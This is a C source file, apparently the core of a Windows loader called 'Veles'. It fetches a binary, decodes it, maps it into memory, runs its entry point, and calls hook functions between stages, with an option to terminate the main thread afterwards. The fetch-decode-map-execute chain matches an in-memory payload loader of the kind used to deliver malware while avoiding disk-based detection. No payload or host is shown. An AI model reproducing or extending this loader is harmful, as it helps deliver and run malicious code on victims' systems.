#include "Windows.h"
#include "instance.h"
#include "config.h"
#include "initialize.h"
#include "fetch.h"
#include "decode.h"
#include "process.h"
#include "execute.h"
#include "lib/hashing.h"
#include "lib/hooks.h"
#include "lib/log.h"
#include "runtime_hooks.h"

static PInstance active_instance = NULL;

BOOL veles_instance_exists(void) { return active_instance != NULL; }

static void release_instance(PInstance instance, BOOL owned) {
    active_instance = NULL;
    if (owned) instance_destroy(instance);
}

static int veles_run_instance(PInstance instance, BOOL owned) {
    if (!instance) return -1;
    active_instance = instance;
    HookContext hook = {0};
    hook.instance = instance;

    Result result = initialize(instance);
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "initialize");
        release_instance(instance, owned);
        return -1;
    }
    DSUCC("initialize done.");

    result = run_after_initialize_hooks(&hook);
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "after_initialize hook");
        release_instance(instance, owned);
        return -1;
    }

    PBYTE binary = NULL;
    SIZE_T binary_length = 0;
    result = fetch(instance, &binary, &binary_length);
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "fetch");
        release_instance(instance, owned);
        return -1;
    }
    DSUCC("fetch done.");

    hook.binary = binary;
    hook.binary_length = binary_length;
    result = run_after_fetch_hooks(&hook);
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "after_fetch hook");
        fetch_cleanup(instance, binary, binary_length);
        release_instance(instance, owned);
        return -1;
    }

    PBYTE decoded = NULL;
    SIZE_T decoded_length = 0;
    result = decode(instance, binary, binary_length, &decoded, &decoded_length);
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "decode");
        fetch_cleanup(instance, binary, binary_length);
        release_instance(instance, owned);
        return -1;
    }
    DSUCC("decode done.");

    hook.binary = decoded;
    hook.binary_length = decoded_length;
    result = run_after_decode_hooks(&hook);
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "after_decode hook");
        decode_cleanup(binary, decoded);
        fetch_cleanup(instance, binary, binary_length);
        release_instance(instance, owned);
        return -1;
    }

    PBYTE entry_point = NULL;
    PVOID mapped_address = NULL;
    SIZE_T mapped_length = 0;
    result = process(instance, decoded, decoded_length, &entry_point, &mapped_address, &mapped_length);
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "process");
        decode_cleanup(binary, decoded);
        fetch_cleanup(instance, binary, binary_length);
        release_instance(instance, owned);
        return -1;
    }
    DSUCC("process done.");

    hook.entry_point = entry_point;
    hook.mapped_address = mapped_address;
    hook.mapped_length = mapped_length;
    result = run_after_process_hooks(&hook);
    decode_cleanup(binary, decoded);
    fetch_cleanup(instance, binary, binary_length);
    hook.binary = NULL;
    hook.binary_length = 0;
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "after_process hook");
        release_instance(instance, owned);
        return -1;
    }

    result = execute(instance, entry_point);
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "execute");
        release_instance(instance, owned);
        return -1;
    }
    DSUCC("execute done.");

    result = run_after_execute_hooks(&hook);
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "after_execute hook");
    }

#ifdef MAIN_THREAD_TERMINATE
    DINFO("Terminating main thread");
    NtTerminateThread(NULL, 0);
    return 0;
#else
    while (TRUE) Sleep(2000);
#endif
}

int veles_run_with_instance(PInstance instance) {
    DINFO("Veles started with a caller-owned instance.");
    return veles_run_instance(instance, FALSE);
}

int veles_run(void) {
    DINFO("Veles started.");
    PInstance instance = NULL;
    Result result = instance_create(&instance);
    if (RESULT_FAILED(result)) {
        DLOG_RESULT(result, "instance_create");
        return -1;
    }
    return veles_run_instance(instance, TRUE);
}
